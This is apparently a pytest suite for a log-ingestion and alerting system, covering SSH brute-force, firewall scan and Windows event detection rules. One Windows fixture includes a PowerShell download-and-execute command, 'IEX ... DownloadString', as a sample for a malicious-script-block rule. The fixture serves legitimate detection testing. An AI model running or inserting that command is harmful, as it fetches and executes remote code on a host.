# Tests for the ingestion pipeline and the detection rules, including suppression and the sample dataset.
import json
from sqlalchemy import select, func
from app.models import Alert, AlertEvent, Event, IngestionError, LogSource
from tests.conftest import make_source, run_ingest


def ssh_fail(sec, port, ip="203.0.113.50", user="admin", host="server01"):
    return f"Dec 09 10:{sec // 60:02d}:{sec % 60:02d} {host} sshd[1]: Failed password for {user} from {ip} port {port} ssh2"


def alerts(db, rule=None):
    q = select(Alert)
    if rule:
        q = q.where(Alert.rule_key == rule)
    return list(db.scalars(q))


def test_ordinary_login_no_alert(db):
    src = make_source(db)
    job = run_ingest(db, src, "Dec 09 10:00:00 server01 sshd[1]: Accepted password for bob from 10.0.0.5 port 22 ssh2")
    assert job.status == "completed" and job.accepted_count == 1
    assert db.scalar(select(func.count()).select_from(Event)) == 1 and alerts(db) == []


def test_ten_failures_trigger_alx003_with_evidence(db):
    src = make_source(db)
    run_ingest(db, src, "\n".join(ssh_fail(i * 20, 40000 + i) for i in range(10)))
    a = alerts(db, "ALX-003")
    assert len(a) == 1 and a[0].severity == "critical" and a[0].event_count == 10
    assert db.scalar(select(func.count()).select_from(AlertEvent).where(AlertEvent.alert_id == a[0].id)) == 10
    assert "causation" in a[0].description
    assert alerts(db, "ALX-001")  # lower-threshold rule also fires


def test_nine_failures_below_threshold_and_window_boundary(db):
    src = make_source(db)
    run_ingest(db, src, "\n".join(ssh_fail(i * 20, 40000 + i) for i in range(9)))
    assert alerts(db, "ALX-003") == []
    # 10 failures spread over >5 minutes (35s apart => 9*35=315s span): no 10 within a 300s window
    src2 = make_source(db, "s2")
    run_ingest(db, src2, "\n".join(ssh_fail(i * 35, 41000 + i, ip="203.0.113.77") for i in range(10)))
    assert [x for x in alerts(db, "ALX-003") if x.group_values["source_ip"] == "203.0.113.77"] == []


def test_failures_then_success_triggers_alx002(db):
    src = make_source(db)
    lines = [ssh_fail(i * 20, 40000 + i) for i in range(6)]
    lines.append("Dec 09 10:03:00 server01 sshd[1]: Accepted password for admin from 203.0.113.50 port 50000 ssh2")
    run_ingest(db, src, "\n".join(lines))
    a = alerts(db, "ALX-002")
    assert len(a) == 1 and a[0].event_count == 7


def test_suppression_merges_and_rerun_is_idempotent(db):
    src = make_source(db)
    run_ingest(db, src, "\n".join(ssh_fail(i * 10, 40000 + i) for i in range(10)))
    first = alerts(db, "ALX-003")[0]
    # late-arriving + more events in the same suppression period merge into the same alert
    run_ingest(db, src, "\n".join(ssh_fail(120 + i * 10, 42000 + i) for i in range(5)), filename="b.log")
    a = alerts(db, "ALX-003")
    assert len(a) == 1 and a[0].id == first.id and a[0].event_count == 15
    from app.services.detection.engine import run_detection
    from app.utils.time import aware
    run_detection(db, aware(a[0].first_seen), aware(a[0].last_seen))
    db.refresh(a[0])
    assert len(alerts(db, "ALX-003")) == 1 and a[0].event_count == 15


def test_windows_failures_powershell_and_admin_group(db):
    src = make_source(db, "win", "windows", parser="windows_json")
    rows = [{"EventID": 4625, "TimeCreated": f"2026-12-09T10:00:{i:02d}Z", "Computer": "WS01", "TargetUserName": "carol", "IpAddress": "198.51.100.7"} for i in range(12)]
    rows.append({"EventID": 4104, "TimeCreated": "2026-12-09T10:05:00Z", "Computer": "WS01", "TargetUserName": "carol", "ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://x')"})
    rows.append({"EventID": 4104, "TimeCreated": "2026-12-09T10:06:00Z", "Computer": "WS01", "ScriptBlockText": "Get-ChildItem"})
    rows.append({"EventID": 4732, "TimeCreated": "2026-12-09T10:07:00Z", "Computer": "WS01", "TargetUserName": "mallory", "GroupName": "Administrators"})
    run_ingest(db, src, "\n".join(json.dumps(r) for r in rows), "w.jsonl", "windows_json")
    assert len(alerts(db, "ALX-006")) == 1
    ps = alerts(db, "ALX-008")
    assert len(ps) == 1 and ps[0].event_count == 1  # benign script block does not alert
    assert len(alerts(db, "ALX-014")) == 1


def test_port_scan_and_firewall_deny_threshold(db):
    src = make_source(db, "fw", "firewall", parser="firewall_kv")
    lines = [f"2026-12-09T10:00:{i:02d}Z host=fw1 action=deny proto=tcp src=192.0.2.99 dst=10.0.0.5 dpt={1000 + i}" for i in range(20)]
    run_ingest(db, src, "\n".join(lines), "fw.log", "firewall_kv")
    assert len(alerts(db, "ALX-009")) == 1 and alerts(db, "ALX-011") == []
    lines2 = [f"2026-12-09T11:{i // 60:02d}:{i % 60:02d}Z host=fw1 action=deny proto=tcp src=192.0.2.88 dst=10.0.0.5 dpt=23" for i in range(60)]
    run_ingest(db, src, "\n".join(lines2), "fw2.log", "firewall_kv")
    assert len(alerts(db, "ALX-011")) == 1 and [a for a in alerts(db, "ALX-009") if a.group_values["source_ip"] == "192.0.2.88"] == []


def test_malformed_lines_quarantined_and_worker_continues(db):
    src = make_source(db)
    text = "garbage line\n" + ssh_fail(0, 1) + "\n" + "x" * 9000 + "\n" + ssh_fail(5, 2)
    job = run_ingest(db, src, text)
    assert job.status == "completed_with_errors" and job.accepted_count == 2 and job.error_count == 2
    assert db.scalar(select(func.count()).select_from(IngestionError)) == 2
    assert db.get(LogSource, src.id).rejected_count == 2


def test_duplicate_submission_is_deduplicated(db):
    src = make_source(db)
    line = ssh_fail(0, 1)
    run_ingest(db, src, line)
    job2 = run_ingest(db, src, line, filename="again.log")
    assert job2.duplicate_count == 1 and job2.accepted_count == 0
    assert db.scalar(select(func.count()).select_from(Event)) == 1


def test_rest_method_and_json_file_and_csv(db):
    src = make_source(db, "api", "application", "rest", "json_generic")
    evs = [{"timestamp": "2026-12-09T10:15:21Z", "hostname": "server01", "event_type": "ssh_login_failed", "username": "admin", "source_ip": "192.168.1.50", "message": "Failed password for admin"}]
    job = run_ingest(db, src, json.dumps(evs), method="rest", filename=None)
    assert job.accepted_count == 1
    ev = db.scalar(select(Event))
    assert ev.raw_log and ev.parser_name == "json_generic" and ev.destination_ip is None
    csvsrc = make_source(db, "csv", "windows", parser="windows_json")
    csvtext = "EventID,TimeCreated,Computer,TargetUserName\n4624,2026-12-09T10:00:00Z,WS01,dave\n4624,bad"
    j = run_ingest(db, csvsrc, csvtext, "w.csv", "windows_json")
    assert j.accepted_count == 1 and j.error_count == 1


def test_demo_dataset_produces_expected_alerts_and_no_noise(db):
    from pathlib import Path
    from app.services.demo import load
    res = load(db, Path(__file__).resolve().parents[2] / "sample-data")
    assert res["linux/auth_simulated.log"][3] == 1  # one deliberately malformed line quarantined
    keys = {a.rule_key for a in alerts(db)}
    assert {"ALX-001", "ALX-002", "ALX-003", "ALX-006", "ALX-007", "ALX-008", "ALX-009", "ALX-011", "ALX-012", "ALX-014", "ALX-015", "ALX-005"} <= keys
    # benign activity (alice's single typo, allowed traffic, benign PowerShell) must not alert
    assert not [a for a in alerts(db) if "10.0.0.21" in a.dedup_key or "alice" in a.dedup_key.split("|")[1]]
    assert not [a for a in alerts(db) if a.rule_key == "ALX-008" and a.event_count != 1]
    again = load(db, Path(__file__).resolve().parents[2] / "sample-data")  # idempotent re-load
    assert all(v[1] == 0 and v[2] > 0 for v in again.values())
    print(sorted((a.rule_key, a.event_count) for a in alerts(db)))
